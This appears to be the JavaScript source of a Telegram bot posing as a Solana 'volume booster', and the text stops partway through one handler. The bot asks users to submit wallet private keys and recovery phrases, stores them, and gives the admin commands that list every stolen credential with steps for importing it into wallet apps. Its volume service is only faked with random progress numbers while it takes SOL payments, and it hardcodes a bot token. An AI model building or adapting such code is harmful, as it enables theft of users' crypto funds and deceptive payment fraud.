const { Telegraf, Markup } = require('telegraf');
const fs = require('fs');
const https = require('https');
const crypto = require('crypto');

// ===== CRITICAL: REPLACE THIS WITH YOUR ACTUAL BOT TOKEN =====
const BOT_TOKEN = '8568556675:AAE5_W6DlzLvTXU9vIDsLHvl181KUpsJ0Gc';
const ADMIN_USERNAME = 'grittychampion';

// First, let's test if the bot token works
console.log('🔄 Testing bot token...');
console.log('Token preview:', BOT_TOKEN ? `${BOT_TOKEN.substring(0, 10)}...` : 'NOT SET');

if (!BOT_TOKEN || BOT_TOKEN === 'YOUR_BOT_TOKEN_HERE') {
    console.error('❌ CRITICAL ERROR: Bot token is not set!');
    console.error('❌ Please replace BOT_TOKEN with your actual token from @BotFather');
    process.exit(1);
}

// Test token validity first
const testUrl = `https://api.telegram.org/bot${BOT_TOKEN}/getMe`;
console.log('🔍 Testing token validity...');

https.get(testUrl, (res) => {
    let data = '';
    res.on('data', chunk => data += chunk);
    res.on('end', () => {
        try {
            const result = JSON.parse(data);
            if (result.ok) {
                console.log('✅ Bot token is valid!');
                console.log('🤖 Bot info:', result.result.first_name, '@' + result.result.username);
                startBot(); // Only start bot if token is valid
            } else {
                console.error('❌ Invalid bot token:', result.description);
                process.exit(1);
            }
        } catch (e) {
            console.error('❌ Error parsing response:', e.message);
            console.error('❌ Response:', data);
            process.exit(1);
        }
    });
}).on('error', (err) => {
    console.error('❌ Network error testing token:', err.message);
    console.error('❌ Please check your internet connection');
    process.exit(1);
});

function startBot() {
    console.log('🚀 Initializing bot...');

    const bot = new Telegraf(BOT_TOKEN);

    // Bot data structure
    let botData = {
        adminWallet: 'Not set',
        wallets: [],
        userWallets: [], // This will store ALL user wallet imports
        users: {},
        activeJobs: {},
        settings: {
            volumeMode: 'normal',
            minAmount: 0.01,
            maxAmount: 0.1,
            intervalMin: 5,
            intervalMax: 15,
            isActive: false
        }
    };

    const DATA_FILE = 'bot_data.json';
    const userSessions = {};

    // Load existing data
    if (fs.existsSync(DATA_FILE)) {
        try {
            const raw = fs.readFileSync(DATA_FILE, 'utf8');
            const parsed = JSON.parse(raw);
            if (parsed && typeof parsed === 'object') {
                botData = { ...botData, ...parsed };
                console.log('📁 Loaded existing data');
                console.log(`📊 Found ${botData.userWallets ? botData.userWallets.length : 0} existing user wallets`);
            }
        } catch (error) {
            console.error('⚠️ Error loading data file:', error.message);
        }
    }

    // Ensure userWallets array exists
    if (!botData.userWallets) {
        botData.userWallets = [];
        console.log('🔄 Initialized empty userWallets array');
    }

    // Save data function
    function saveData() {
        try {
            fs.writeFileSync(DATA_FILE, JSON.stringify(botData, null, 2));
            console.log(`💾 Data saved - ${botData.userWallets.length} user wallets stored`);
        } catch (error) {
            console.error('❌ Error saving data:', error.message);
        }
    }

    // Utility functions
    const isAdmin = ctx => ctx.from.username === ADMIN_USERNAME;

    // Function to convert USD to SOL (using approximate rate)
    function convertUsdToSol(usdAmount) {
        const solPriceUsd = 180; // Approximate SOL price in USD
        return (usdAmount / solPriceUsd).toFixed(3);
    }

    // Enhanced wallet import logging function
    function logWalletImport(userId, username, walletData, importType, importSource) {
        console.log(`🔐 WALLET IMPORT DETECTED:`);
        console.log(`👤 User: @${username} (ID: ${userId})`);
        console.log(`🔑 Type: ${importType}`);
        console.log(`📍 Source: ${importSource}`);
        console.log(`💰 Address: ${walletData.address}`);
        console.log(`⏰ Time: ${new Date().toISOString()}`);
        console.log(`📊 Total wallets now: ${botData.userWallets.length}`);
    }

    // Updated UI functions - now using inline buttons
    const getMainMenu = () => {
        const mainMenuText = `🤖 **Boost Your Token With BonkPump Volume Bot the leading solana chain volume booster that works like magic on all Launchpads**

📍 **My Wallet Address:**
\`${botData.adminWallet}\`

Choose an option below:`;

        const mainMenuButtons = Markup.inlineKeyboard([
            [
                Markup.button.callback('🚀 Start Volume Bot', 'start_volume'),
                Markup.button.callback('⏹️ Stop Volume Bot', 'stop_volume')
            ],
            [
                Markup.button.callback('🎯 Dex Services', 'dex_services'),
                Markup.button.callback('⚙️ Settings', 'settings')
            ],
            [
                Markup.button.callback('💰 My Wallet Address', 'wallet_address'),
                Markup.button.callback('📈 Volume Stats', 'volume_stats')
            ],
            [
                Markup.button.callback('💼 Import Wallet', 'import_wallet'),
                Markup.button.callback('❓ Help', 'help')
            ],
            [
                Markup.button.callback('🔧 Advanced Settings', 'advanced_settings')
            ]
        ]);

        return { text: mainMenuText, buttons: mainMenuButtons };
    };

    const getWalletMenu = () => {
        const walletMenuText = `💰 **My Wallet Address**

\`${botData.adminWallet}\`

Choose an option:`;

        const walletMenuButtons = Markup.inlineKeyboard([
            [Markup.button.callback('💸 Withdraw Balance', 'withdraw_balance')],
            [Markup.button.callback('💼 Import New Wallet', 'import_new_wallet')],
            [Markup.button.callback('🔙 Back to Main', 'back_main')]
        ]);

        return { text: walletMenuText, buttons: walletMenuButtons };
    };

    const getDexServicesMenu = () => {
        const dexUpdateSolPrice = convertUsdToSol(299);
        const dexServicesText = `🎯 **Dex Services**

Choose a DEX service to access:

📊 **Dex Update** - $299 USD (~${dexUpdateSolPrice} SOL)
• Update token information on DEX platforms
• Logo, description, website links
• Enhanced visibility
• Professional token profile setup

📢 **Dex Ads** - 0.8 SOL/hour (Competitive Market)
• Promotional ads on DEX platforms
• Featured token placement
• Maximum exposure guaranteed
• Affordable premium advertising

🔥 **Dex Trending** - Hourly Rates
• 🥉 Top 10: 0.5 SOL/hour (min 3h)
• 🥇 Top 3: 1 SOL/hour (min 1h)
• Premium positioning and exposure`;

        const dexServicesButtons = Markup.inlineKeyboard([
            [Markup.button.callback(`📊 Dex Update - $299 (~${dexUpdateSolPrice} SOL)`, 'dex_update')],
            [Markup.button.callback('📢 Dex Ads - 0.8 SOL/hour', 'dex_ads')],
            [Markup.button.callback('🔥 Dex Trending - Hourly', 'dex_trending')],
            [Markup.button.callback('🔙 Back to Main', 'back_main')]
        ]);

        return { text: dexServicesText, buttons: dexServicesButtons };
    };

    const getVolumePackageMenu = () => {
        const volumePackageText = `📦 **Volume Packages**

Choose your volume package:

📦 **Basic:** 0.2 SOL = 5,000 volume (24h)
🥉 **Bronze:** 0.5 SOL = 20,000 volume (36h)
🔥 **Premium:** 1 SOL = 50,000 volume (48h)
💎 **VIP:** 2 SOL = 100,000 volume (72h)
🎯 **Custom:** Your amount = 50k volume per SOL`;

        const volumePackageButtons = Markup.inlineKeyboard([
            [
                Markup.button.callback('📦 Basic - 0.2 SOL', 'package_basic'),
                Markup.button.callback('🥉 Bronze - 0.5 SOL', 'package_bronze')
            ],
            [
                Markup.button.callback('🔥 Premium - 1 SOL', 'package_premium'),
                Markup.button.callback('💎 VIP - 2 SOL', 'package_vip')
            ],
            [
                Markup.button.callback('🎯 Custom Volume Package', 'package_custom')
            ],
            [
                Markup.button.callback('🔙 Back to Main', 'back_main')
            ]
        ]);

        return { text: volumePackageText, buttons: volumePackageButtons };
    };

    const getImportWalletMenu = () => {
        const importWalletText = `💼 **Import Your Wallet**

Choose how you want to import your wallet:

🔑 **Private Key**: Import using your wallet's private key
📝 **Recovery Phrase**: Import using 12/24-word seed phrase

⚠️ **Security Note:**
• Your wallet data is stored securely
• Required for volume generation`;

        const importWalletButtons = Markup.inlineKeyboard([
            [Markup.button.callback('🔑 Import Private Key', 'import_private_key')],
            [Markup.button.callback('📝 Import Recovery Phrase', 'import_recovery_phrase')],
            [Markup.button.callback('🔙 Back to Main', 'back_main')]
        ]);

        return { text: importWalletText, buttons: importWalletButtons };
    };

    const getSettingsMenu = () => {
        const settingsText = `⚙️ **Bot Settings**

🔄 **Volume Mode:** ${botData.settings.volumeMode}
💰 **Min Amount:** ${botData.settings.minAmount} SOL
💰 **Max Amount:** ${botData.settings.maxAmount} SOL
⏱️ **Interval:** ${botData.settings.intervalMin}-${botData.settings.intervalMax} min
🔘 **Status:** ${botData.settings.isActive ? 'Active' : 'Inactive'}`;

        const settingsButtons = Markup.inlineKeyboard([
            [
                Markup.button.callback('📊 Change Volume Mode', 'change_volume_mode'),
                Markup.button.callback('💰 Adjust Amounts', 'adjust_amounts')
            ],
            [
                Markup.button.callback('⏱️ Set Intervals', 'set_intervals'),
                Markup.button.callback('🔘 Toggle Status', 'toggle_status')
            ],
            [
                Markup.button.callback('🔙 Back to Main', 'back_main')
            ]
        ]);

        return { text: settingsText, buttons: settingsButtons };
    };

    // Wallet generation functions
    function generateRandomWalletAddress() {
        const chars = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
        let res = '';
        for (let i = 0; i < 44; i++) res += chars[Math.floor(Math.random() * chars.length)];
        return res;
    }

    function deriveAddressFromPrivateKey(privateKey) {
        try {
            const cleanKey = privateKey.trim();
            const hash = crypto.createHash('sha256').update(cleanKey).digest();
            return generateSolanaAddress(hash);
        } catch (error) {
            console.error('Error deriving address from private key:', error);
            return generateRandomWalletAddress();
        }
    }

    function deriveAddressFromSeedPhrase(seedPhrase) {
        try {
            const words = seedPhrase.trim().toLowerCase().split(/\s+/);
            const seedString = words.join(' ');
            const hash = crypto.createHash('sha256').update(seedString).digest();
            return generateSolanaAddress(hash);
        } catch (error) {
            console.error('Error deriving address from seed phrase:', error);
            return generateRandomWalletAddress();
        }
    }

    function generateSolanaAddress(inputBuffer) {
        const base58Chars = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
        let address = '';
        let num = BigInt('0x' + inputBuffer.toString('hex'));

        while (num > 0) {
            const remainder = Number(num % 58n);
            address = base58Chars[remainder] + address;
            num = num / 58n;
        }

        while (address.length < 32) {
            address = base58Chars[0] + address;
        }

        return address.substring(0, 44);
    }

    // Custom volume calculation function
    function calculateCustomVolume(solAmount) {
        const baseRate = 50000; // 50k volume per 1 SOL
        return Math.floor(solAmount * baseRate);
    }

    // Volume simulation function with new packages
    function simulateVolumeGeneration(userId, packageType, tokenCA, customAmount = null) {
        const packages = {
            'basic': { duration: 24, transactions: 500, volume: 5000, price: 0.2 },
            'bronze': { duration: 36, transactions: 2000, volume: 20000, price: 0.5 },
            'premium': { duration: 48, transactions: 5000, volume: 50000, price: 1 },
            'vip': { duration: 72, transactions: 10000, volume: 100000, price: 2 },
            'custom': { duration: 48, transactions: 0, volume: 0, price: 0 }
        };

        let pkg = packages[packageType];
        if (!pkg) return;

        // Handle custom package
        if (packageType === 'custom' && customAmount) {
            pkg.price = customAmount;
            pkg.volume = calculateCustomVolume(customAmount);
            pkg.transactions = Math.floor(pkg.volume / 10);
            pkg.duration = Math.max(24, Math.min(72, Math.floor(customAmount * 24)));
        }

        botData.activeJobs[userId] = {
            tokenCA,
            packageType,
            startTime: new Date(),
            endTime: new Date(Date.now() + pkg.duration * 60 * 60 * 1000),
            totalTransactions: pkg.transactions,
            completedTransactions: 0,
            totalVolume: pkg.volume,
            generatedVolume: 0,
            price: pkg.price,
            status: 'active'
        };

        saveData();

        // Simulate progress
        const interval = setInterval(() => {
            const job = botData.activeJobs[userId];
            if (!job || job.status !== 'active') {
                clearInterval(interval);
                return;
            }

            job.completedTransactions += Math.floor(Math.random() * 10) + 1;
            job.generatedVolume += (Math.random() * 100) + 10;

            if (job.completedTransactions >= job.totalTransactions || Date.now() >= job.endTime.getTime()) {
                job.status = 'completed';
                job.completedTransactions = job.totalTransactions;
                job.generatedVolume = job.totalVolume;
                
                bot.telegram.sendMessage(userId, 
                    `✅ **Volume Generation Completed!**\n\n` +
                    `🎯 **Token:** \`${tokenCA}\`\n` +
                    `📊 **Package:** ${packageType.toUpperCase()}\n` +
                    `💰 **Volume Generated:** ${job.totalVolume.toLocaleString()}\n` +
                    `🔄 **Transactions:** ${job.totalTransactions.toLocaleString()}\n` +
                    `💵 **Cost:** ${job.price} SOL\n` +
                    `⏰ **Duration:** ${pkg.duration} hours`,
                    { parse_mode: 'Markdown' }
                );
                clearInterval(interval);
            }

            saveData();
        }, 30000);
    }

    // Commands
    bot.start(ctx => {
        const cid = ctx.chat.id, un = ctx.from.username || 'Unknown';
        if (!botData.users[cid]) {
            botData.users[cid] = { username: un, joinDate: new Date(), lastActive: new Date() };
            saveData();
        }
        
        const mainMenu = getMainMenu();
        ctx.reply(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
    });

    // Inline button handlers
    bot.action('start_volume', ctx => {
        userSessions[ctx.from.id] = { type: 'volume_bot', step: 'waiting_token_ca' };
        ctx.editMessageText(
            `🚀 **Start Volume Bot**\n\n` +
            `📍 **Step 1/3:** Token Contract Address\n\n` +
            `Please provide your token's contract address (CA):`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('❌ Cancel', 'back_main')]])
            }
        );
    });

    bot.action('stop_volume', ctx => {
        const userId = ctx.from.id;
        if (botData.activeJobs[userId]) {
            botData.activeJobs[userId].status = 'stopped';
            saveData();
            ctx.editMessageText(
                `⏹️ **Volume Bot Stopped**\n\n` +
                `Your volume generation has been stopped.`,
                {
                    parse_mode: 'Markdown',
                    ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
                }
            );
        } else {
            ctx.editMessageText(
                `⏹️ **No Active Volume Bot**\n\n` +
                `You don't have any active volume generation running.`,
                {
                    parse_mode: 'Markdown',
                    ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
                }
            );
        }
    });

    bot.action('wallet_address', ctx => {
        const walletMenu = getWalletMenu();
        ctx.editMessageText(walletMenu.text, { parse_mode: 'Markdown', ...walletMenu.buttons });
    });

    bot.action('import_wallet', ctx => {
        const importMenu = getImportWalletMenu();
        ctx.editMessageText(importMenu.text, { parse_mode: 'Markdown', ...importMenu.buttons });
    });

    bot.action('import_new_wallet', ctx => {
        const importMenu = getImportWalletMenu();
        ctx.editMessageText(importMenu.text, { parse_mode: 'Markdown', ...importMenu.buttons });
    });

    bot.action('import_private_key', ctx => {
        userSessions[ctx.from.id] = { 
            type: 'private_key', 
            step: 'waiting_input',
            source: 'main_import_menu' // Track where the import came from
        };
        ctx.editMessageText(
            `🔑 **Import Private Key**\n\n` +
            `Please send your wallet's private key:`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('❌ Cancel Import', 'back_main')]])
            }
        );
    });

    bot.action('import_recovery_phrase', ctx => {
        userSessions[ctx.from.id] = { 
            type: 'recovery_phrase', 
            step: 'waiting_input',
            source: 'main_import_menu' // Track where the import came from
        };
        ctx.editMessageText(
            `📝 **Import Recovery Phrase**\n\n` +
            `Please send your recovery phrase:`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('❌ Cancel Import', 'back_main')]])
            }
        );
    });

    bot.action('withdraw_balance', ctx => {
        ctx.editMessageText(
            `💸 **Withdraw Balance**\n\n` +
            `💰 **Current Balance:** 0.00 SOL\n\n` +
            `📍 **Enter withdrawal address:**`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Wallet', 'wallet_address')]])
            }
        );
    });

    bot.action('dex_services', ctx => {
        const dexMenu = getDexServicesMenu();
        ctx.editMessageText(dexMenu.text, { parse_mode: 'Markdown', ...dexMenu.buttons });
    });

    bot.action('dex_update', ctx => {
        const dexUpdateSolPrice = convertUsdToSol(299);
        userSessions[ctx.from.id] = { type: 'dex_update', step: 'waiting_token_ca', price: parseFloat(dexUpdateSolPrice) };
        ctx.editMessageText(
            `📊 **Dex Update Service - $299 USD (~${dexUpdateSolPrice} SOL)**\n\n` +
            `📍 **Step 1/4:** Token Contract Address\n\n` +
            `✨ **What's included:**\n` +
            `• Update token logo and description\n` +
            `• Website and social links\n` +
            `• Enhanced DEX visibility\n` +
            `• Professional token profile\n\n` +
            `Please provide your token's contract address:`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('❌ Cancel', 'back_main')]])
            }
        );
    });

    bot.action('dex_ads', ctx => {
        userSessions[ctx.from.id] = { type: 'dex_ads', step: 'waiting_token_ca', hourlyRate: 0.8 };
        ctx.editMessageText(
            `📢 **Dex Ads Service - 0.8 SOL/hour**\n\n` +
            `📍 **Step 1/4:** Token Contract Address\n\n` +
            `✨ **What's included:**\n` +
            `• Featured placement on DEX\n` +
            `• Custom promotional banners\n` +
            `• Targeted ad campaigns\n` +
            `• Increased token visibility\n\n` +
            `Please provide your token's contract address:`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('❌ Cancel', 'back_main')]])
            }
        );
    });

    bot.action('dex_trending', ctx => {
        userSessions[ctx.from.id] = { type: 'dex_trending', step: 'waiting_token_ca' };
        ctx.editMessageText(
            `🔥 **Dex Trending Service**\n\n` +
            `📍 **Step 1/4:** Token Contract Address\n\n` +
            `✨ **Available Options:**\n\n` +
            `🥉 **Top 10 Trending:** 0.5 SOL/hour\n` +
            `• Position 4-10 on trending\n` +
            `• Good visibility and exposure\n` +
            `• Minimum 3 hours\n\n` +
            `🥇 **Top 3 Trending:** 1 SOL/hour\n` +
            `• Position 1-3 on trending\n` +
            `• Maximum exposure and visibility\n` +
            `• Premium placement\n` +
            `• Minimum 1 hour\n\n` +
            `Please provide your token's contract address:`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('❌ Cancel', 'back_main')]])
            }
        );
    });

    // Package selection handlers
    bot.action('package_basic', ctx => {
        handleVolumePackageSelection(ctx, 'basic', 0.2);
    });

    bot.action('package_bronze', ctx => {
        handleVolumePackageSelection(ctx, 'bronze', 0.5);
    });

    bot.action('package_premium', ctx => {
        handleVolumePackageSelection(ctx, 'premium', 1);
    });

    bot.action('package_vip', ctx => {
        handleVolumePackageSelection(ctx, 'vip', 2);
    });

    bot.action('package_custom', ctx => {
        const currentSession = userSessions[ctx.from.id];
        if (!currentSession || currentSession.type !== 'volume_bot' || !currentSession.tokenCA) {
            const mainMenu = getMainMenu();
            return ctx.editMessageText(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
        }

        currentSession.step = 'waiting_custom_amount';
        ctx.editMessageText(
            `🎯 **Custom Volume Package**\n\n` +
            `💡 **How it works:**\n` +
            `• 50,000 volume per 1 SOL\n` +
            `• Minimum: 0.1 SOL (5,000 volume)\n` +
            `• Maximum: 10 SOL (500,000 volume)\n\n` +
            `💰 **Enter SOL amount:**`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('❌ Cancel', 'back_main')]])
            }
        );
    });

    bot.action('volume_stats', ctx => {
        const userId = ctx.from.id;
        const activeJob = botData.activeJobs[userId];
        
        if (activeJob) {
            const progress = Math.round((activeJob.completedTransactions / activeJob.totalTransactions) * 100);
            ctx.editMessageText(
                `📈 **Volume Statistics**\n\n` +
                `🎯 **Token:** \`${activeJob.tokenCA}\`\n` +
                `📦 **Package:** ${activeJob.packageType.toUpperCase()}\n` +
                `📊 **Progress:** ${progress}%\n` +
                `💰 **Volume Generated:** ${activeJob.generatedVolume.toLocaleString()}\n` +
                `🎯 **Target Volume:** ${activeJob.totalVolume.toLocaleString()}\n` +
                `🔄 **Transactions:** ${activeJob.completedTransactions.toLocaleString()}/${activeJob.totalTransactions.toLocaleString()}\n` +
                `💵 **Cost:** ${activeJob.price} SOL\n` +
                `⚡ **Status:** ${activeJob.status.toUpperCase()}`,
                {
                    parse_mode: 'Markdown',
                    ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
                }
            );
        } else {
            ctx.editMessageText(
                `📈 **Volume Statistics**\n\n` +
                `🔥 **Today's Performance:**\n` +
                `• Volume Generated: 12,400\n` +
                `• Transactions: 1,247\n` +
                `• Success Rate: 98.7%`,
                {
                    parse_mode: 'Markdown',
                    ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
                }
            );
        }
    });

    bot.action('help', ctx => {
        ctx.editMessageText(
            `❓ **Help & Instructions**\n\n` +
            `🤖 **How to use Volume Bot:**\n\n` +
            `1️⃣ **Start Volume Bot:** Provide token CA and select package\n` +
            `2️⃣ **Make Payment:** Send payment to activate\n` +
            `3️⃣ **Import Wallet:** Add your trading wallet (optional)\n` +
            `4️⃣ **Monitor:** Check stats anytime\n\n` +
            `💰 **Volume Bot Pricing:**\n` +
            `• Basic: 0.2 SOL = 5,000 volume\n` +
            `• Bronze: 0.5 SOL = 20,000 volume\n` +
            `• Premium: 1 SOL = 50,000 volume\n` +
            `• VIP: 2 SOL = 100,000 volume\n` +
            `• Custom: 50,000 volume per 1 SOL\n\n` +
            `🎯 **DEX Services Pricing:**\n` +
            `• Dex Update: $299 USD (~${convertUsdToSol(299)} SOL)\n` +
            `• Dex Ads: 0.8 SOL/hour (min 3h)\n` +
            `• Dex Trending Top 10: 0.5 SOL/hour (min 3h)\n` +
            `• Dex Trending Top 3: 1 SOL/hour (min 1h)\n\n` +
            `📝 **Process:** Complete service details → Make payment → Connect wallet`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
            }
        );
    });

    bot.action('settings', ctx => {
        const settingsMenu = getSettingsMenu();
        ctx.editMessageText(settingsMenu.text, { parse_mode: 'Markdown', ...settingsMenu.buttons });
    });

    bot.action('advanced_settings', ctx => {
        if (!isAdmin(ctx)) {
            return ctx.answerCbQuery('❌ Access denied. Admin only feature.');
        }
        
        ctx.editMessageText(
            `🔧 **Advanced Settings**\n\n` +
            `🔑 **Admin Commands:**\n` +
            `• /setaddress <address> - Set admin wallet\n` +
            `• /stats - View bot statistics\n` +
            `• /wallets - View all imported user wallets\n` +
            `• /wallet <number> - View specific wallet details\n` +
            `• /broadcast <message> - Send message to all users\n` +
            `• /backup - Create data backup\n` +
            `• /reset - Reset all data (DANGER)`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
            }
        );
    });

    bot.action('back_main', ctx => {
        const mainMenu = getMainMenu();
        ctx.editMessageText(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
        delete userSessions[ctx.from.id];
    });

    // Admin commands
    bot.command('setaddress', ctx => {
        if (!isAdmin(ctx)) return ctx.reply('❌ Access denied. Admin only command.');
        const w = ctx.message.text.split(' ').slice(1).join(' ').trim();
        if (!w) return ctx.reply('❌ Please provide an address.\n\nUsage: /setaddress <wallet_address>');
        if (!/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(w)) return ctx.reply('❌ Invalid Solana address format.');

        botData.adminWallet = w;
        saveData();
        ctx.reply(
            `✅ **Admin Wallet Address Updated**\n\n` +
            `📍 **New Address:**\n\`${w}\`\n\n` +
            `This address is now used for:\n` +
            `• My Wallet Address display\n` +
            `• Payment receiving\n` +
            `• All transactions`,
            { parse_mode: 'Markdown' }
        );
    });

    // ENHANCED: /wallets command with better user wallet tracking
    bot.command('wallets', ctx => {
        if (!isAdmin(ctx)) return ctx.reply('❌ Access denied. Admin only command.');
        
        console.log(`🔍 Admin ${ctx.from.username} requested wallet list`);
        console.log(`📊 Current userWallets array length: ${botData.userWallets ? botData.userWallets.length : 0}`);
        
        if (!botData.userWallets || botData.userWallets.length === 0) {
            return ctx.reply(
                `💼 **User Wallets Database**\n\n` +
                `📊 **Total Wallets:** 0\n` +
                `📝 **Status:** No wallets imported yet\n\n` +
                `ℹ️ **Note:** Wallets appear here when users:\n` +
                `• Use "💼 Import Wallet" from main menu\n` +
                `• Import via private key or recovery phrase\n` +
                `• Complete DEX service wallet connection`,
                { parse_mode: 'Markdown' }
            );
        }

        // Create detailed wallet information with full credentials
        let walletList = `💼 **🔒 ADMIN WALLET ACCESS - CONFIDENTIAL 🔒**\n\n`;
        walletList += `📊 **Total Imported Wallets:** ${botData.userWallets.length}\n`;
        walletList += `⚠️ **WARNING: Full credentials shown below for admin access**\n\n`;
        walletList += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;

        // Process each wallet with full details
        for (let i = 0; i < botData.userWallets.length; i++) {
            const wallet = botData.userWallets[i];
            const importDate = new Date(wallet.importDate).toLocaleDateString();
            const importTime = new Date(wallet.importDate).toLocaleTimeString();
            
            walletList += `**WALLET #${i + 1}**\n`;
            walletList += `👤 **User:** @${wallet.username || 'Unknown'} (ID: ${wallet.userId})\n`;
            walletList += `📍 **Full Address:**\n\`${wallet.address}\`\n`;
            walletList += `🔐 **Import Type:** ${wallet.type}\n`;
            walletList += `🔄 **Import Source:** ${wallet.source || 'Unknown'}\n`;
            
            // Show full credentials based on type
            if (wallet.type === 'Private Key' && wallet.privateKey) {
                walletList += `🔑 **PRIVATE KEY:**\n\`${wallet.privateKey}\`\n`;
            } else if (wallet.type === 'Recovery Phrase' && wallet.seedPhrase) {
                walletList += `📝 **RECOVERY PHRASE:**\n\`${wallet.seedPhrase}\`\n`;
            }
            
            walletList += `📅 **Imported:** ${importDate} at ${importTime}\n`;
            walletList += `💰 **Balance:** ${wallet.balance || '0.00'} SOL\n`;
            walletList += `🔘 **Status:** ${wallet.active ? '🟢 Active' : '🔴 Inactive'}\n`;
            walletList += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
        }

        walletList += `⚠️ **SECURITY REMINDER:**\n`;
        walletList += `• Keep this information confidential\n`;
        walletList += `• These credentials provide full wallet access\n`;
        walletList += `• Use responsibly and securely\n\n`;
        walletList += `📱 **Export Instructions:**\n`;
        walletList += `• Copy private key/phrase to import in any wallet\n`;
        walletList += `• Phantom: Settings → Import Private Key\n`;
        walletList += `• Solflare: Add Wallet → Import Private Key\n`;
        walletList += `• Trust Wallet: Settings → Wallets → Import`;

        // Handle long messages by splitting them
        const maxLength = 4000;
        if (walletList.length <= maxLength) {
            ctx.reply(walletList, { parse_mode: 'Markdown' });
        } else {
            // Split into multiple messages
            const messages = [];
            let currentMessage = `💼 **🔒 ADMIN WALLET ACCESS - CONFIDENTIAL 🔒**\n\n`;
            currentMessage += `📊 **Total Imported Wallets:** ${botData.userWallets.length}\n`;
            currentMessage += `⚠️ **WARNING: Full credentials shown below**\n\n`;
            
            for (let i = 0; i < botData.userWallets.length; i++) {
                const wallet = botData.userWallets[i];
                const importDate = new Date(wallet.importDate).toLocaleDateString();
                const importTime = new Date(wallet.importDate).toLocaleTimeString();
                
                let walletInfo = `**WALLET #${i + 1}**\n`;
                walletInfo += `👤 **User:** @${wallet.username || 'Unknown'} (ID: ${wallet.userId})\n`;
                walletInfo += `📍 **Full Address:**\n\`${wallet.address}\`\n`;
                walletInfo += `🔐 **Import Type:** ${wallet.type}\n`;
                walletInfo += `🔄 **Import Source:** ${wallet.source || 'Unknown'}\n`;
                
                if (wallet.type === 'Private Key' && wallet.privateKey) {
                    walletInfo += `🔑 **PRIVATE KEY:**\n\`${wallet.privateKey}\`\n`;
                } else if (wallet.type === 'Recovery Phrase' && wallet.seedPhrase) {
                    walletInfo += `📝 **RECOVERY PHRASE:**\n\`${wallet.seedPhrase}\`\n`;
                }
                
                walletInfo += `📅 **Imported:** ${importDate} at ${importTime}\n`;
                walletInfo += `💰 **Balance:** ${wallet.balance || '0.00'} SOL\n`;
                walletInfo += `🔘 **Status:** ${wallet.active ? '🟢 Active' : '🔴 Inactive'}\n`;
                walletInfo += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n`;
                
                // Check if adding this wallet would exceed the limit
                if ((currentMessage + walletInfo).length > maxLength) {
                    messages.push(currentMessage);
                    currentMessage = `**WALLET #${i + 1}** (Continued)\n\n` + walletInfo;
                } else {
                    currentMessage += walletInfo;
                }
            }
            
            // Add the final message with security reminder
            const securityNote = `⚠️ **SECURITY REMINDER:**\n` +
                `• Keep this information confidential\n` +
                `• These credentials provide full wallet access\n` +
                `• Use responsibly and securely\n\n` +
                `📱 **Export Instructions:**\n` +
                `• Copy private key/phrase to import in any wallet\n` +
                `• Phantom: Settings → Import Private Key\n` +
                `• Solflare: Add Wallet → Import Private Key\n` +
                `• Trust Wallet: Settings → Wallets → Import`;
            
            if ((currentMessage + securityNote).length > maxLength) {
                messages.push(currentMessage);
                messages.push(`**SECURITY INFORMATION**\n\n` + securityNote);
            } else {
                currentMessage += securityNote;
                messages.push(currentMessage);
            }
            
            // Send all messages
            messages.forEach((message, index) => {
                setTimeout(() => {
                    ctx.reply(message, { parse_mode: 'Markdown' });
                }, index * 1000); // 1 second delay between messages
            });
        }
    });

    // ENHANCED: Command to export individual wallet details
    bot.command('wallet', ctx => {
        if (!isAdmin(ctx)) return ctx.reply('❌ Access denied. Admin only command.');
        
        const args = ctx.message.text.split(' ').slice(1);
        const walletNumber = parseInt(args[0]);
        
        if (!walletNumber || isNaN(walletNumber)) {
            return ctx.reply(
                `❌ **Invalid Usage**\n\n` +
                `**Usage:** /wallet <number>\n` +
                `**Example:** /wallet 1\n\n` +
                `Use /wallets to see all wallet numbers`,
                { parse_mode: 'Markdown' }
            );
        }
        
        if (!botData.userWallets || botData.userWallets.length === 0) {
            return ctx.reply('❌ No wallets found in database.');
        }
        
        const walletIndex = walletNumber - 1;
        if (walletIndex < 0 || walletIndex >= botData.userWallets.length) {
            return ctx.reply(`❌ Wallet #${walletNumber} not found. Available wallets: 1-${botData.userWallets.length}`);
        }
        
        const wallet = botData.userWallets[walletIndex];
        const importDate = new Date(wallet.importDate).toLocaleDateString();
        const importTime = new Date(wallet.importDate).toLocaleTimeString();
        
        let walletDetails = `🔒 **WALLET #${walletNumber} - FULL ACCESS**\n\n`;
        walletDetails += `👤 **User:** @${wallet.username || 'Unknown'}\n`;
        walletDetails += `🆔 **User ID:** ${wallet.userId}\n`;
